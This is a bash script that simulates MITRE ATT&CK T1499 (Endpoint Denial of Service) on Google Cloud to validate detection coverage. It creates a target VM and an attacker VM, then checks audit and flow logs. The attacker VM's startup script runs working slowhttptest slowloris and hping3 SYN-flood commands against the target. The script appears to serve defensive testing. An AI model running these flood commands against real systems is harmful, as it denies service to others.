#!/usr/bin/env bash
# Source common utilities if they exist
COMMON_SCRIPT="$(dirname "$0")/../common.sh"
if [ -f "${COMMON_SCRIPT}" ]; then
    source "${COMMON_SCRIPT}"
fi

# MITRE ATT&CK Mapping Script
# Technique: T1499 - Endpoint Denial of Service
# Tactics: impact
# Platform: Google Cloud Platform (GCP)
# 
# Description:
# Adversaries may perform Endpoint Denial of Service (DoS) attacks to degrade or block the availability of services to users. 
# This script simulates T1499 by creating a target VM and an attacker VM that attempts to exhaust its resources (CPU/Memory/Connections).

# Project configuration
PROJECT_ID="${PROJECT_SECURE:-$(run_gcloud config get-value project)}"
ZONE="us-east1-b"
ATTACKER_NAME="ttp-sim-t1499-attacker-$(date +%s)"
TARGET_NAME="ttp-sim-t1499-target-$(date +%s)"
NETWORK="mitre-net-1782778551"
SUBNET="mitre-net-1782778551-subnet"

# Function fallback if common.sh is not available

echo "====================================================================="
echo "Evaluating GCP Coverage for T1499 (Endpoint Denial of Service)..."
echo "Tactics: impact"
echo "Project ID: ${PROJECT_ID}"
echo "====================================================================="

# 1. Prevention / Organization Policies
echo "[*] Checking associated Organization Policies..."
# Check for policies that might limit instance creation or exposure
run_gcloud org-policies describe constraints/compute.disableSerialPortAccess --project "${PROJECT_ID}" || echo "Policy not found or error."

# 2. Detection / Security Command Center (SCC)
echo "[*] Querying Security Command Center for related findings..."
if [ -n "${ORG_ID}" ]; then
  run_gcloud scc findings list "${ORG_ID}" --location=global \
    --filter="state=\"ACTIVE\" AND category=\"RESOURCE_EXHAUSTION\"" \
    --limit=5
else
  echo "ORG_ID not set, skipping SCC query."
fi

# 3. Telemetry / Cloud Audit Logs
echo "[*] Simulating Cloud Logging query for telemetry..."
run_gcloud logging read "logName=\"projects/${PROJECT_ID}/logs/cloudaudit.googleapis.com%2Factivity\" AND protoPayload.methodName=\"v1.compute.instances.insert\"" --limit=5 --project "${PROJECT_ID}"

echo ""
echo "====================================================================="
echo "ACTIVE SIMULATION: T1499 - Endpoint Denial of Service"
echo "====================================================================="

# --- SETUP ---
echo "[*] SETUP: Creating Target VM..."
run_gcloud compute instances create "${TARGET_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --project "${PROJECT_ID}" \
    --network="${NETWORK}" \
    --subnet="${SUBNET}" \
    --shielded-secure-boot \
    --no-address --quiet || { echo "Failed to create target instance. Exiting."; exit 1; }

TARGET_IP=$(run_gcloud compute instances describe "${TARGET_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}" --format="get(networkInterfaces[0].networkIP)")
echo "[*] SETUP: Target Internal IP: ${TARGET_IP}"

# Create a temporary startup script for the attacker to perform resource exhaustion
# Use mktemp so concurrent runs cannot clobber each other's script.
STARTUP_SCRIPT=$(mktemp /tmp/startup_script_t1499.XXXXXXXX.sh)
cat <<EOF > "${STARTUP_SCRIPT}"
#! /bin/bash
# Install tool for DoS simulation (slowloris or similar for connection exhaustion)
apt-get update && apt-get install -y slowhttptest hping3

# Simulating application-level connection exhaustion (HTTP)
# Even if the target isn't running a web server, the attempt to establish many connections is the TTP.
slowhttptest -c 1000 -H -g -o slowloris_stats -i 10 -r 200 -t GET -u http://${TARGET_IP} -x 24 -p 3 &

# Simulating TCP SYN flood for service exhaustion
hping3 -S --flood -V -p 80 ${TARGET_IP} --count 10000 &

wait
EOF

echo "[*] SETUP: Creating Attacker VM with startup script..."
run_gcloud compute instances create "${ATTACKER_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --project "${PROJECT_ID}" \
    --network="${NETWORK}" \
    --subnet="${SUBNET}" \
    --shielded-secure-boot \
    --metadata-from-file="startup-script=${STARTUP_SCRIPT}" \
    --no-address --quiet || { echo "Failed to create attacker instance. Exiting."; exit 1; }

# --- EXECUTION ---
echo "[*] EXECUTION: Endpoint DoS simulation is running via attacker startup script..."

# --- VALIDATION ---
echo "[*] VALIDATION: Verifying simulation intent and telemetry..."
echo "Waiting 60 seconds for simulation to execute..."
sleep 60

# Check for firewall logs or VPC flow logs
echo "Checking VPC Flow Logs for high connection counts..."
run_gcloud logging read "resource.type=\"gce_subnetwork\" AND jsonPayload.connection.dest_ip=\"${TARGET_IP}\"" \
    --project "${PROJECT_ID}" --limit 10 --format="table(timestamp, jsonPayload.connection.src_ip, jsonPayload.connection.dest_ip, jsonPayload.bytes_sent)"

# --- TEARDOWN ---
echo "[*] TEARDOWN: Removing temporary instances..."
run_gcloud compute instances delete "${ATTACKER_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}"
run_gcloud compute instances delete "${TARGET_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}"
rm -f "${STARTUP_SCRIPT}"

echo ""
echo "[+] T1499 Simulation and Coverage mapping complete."
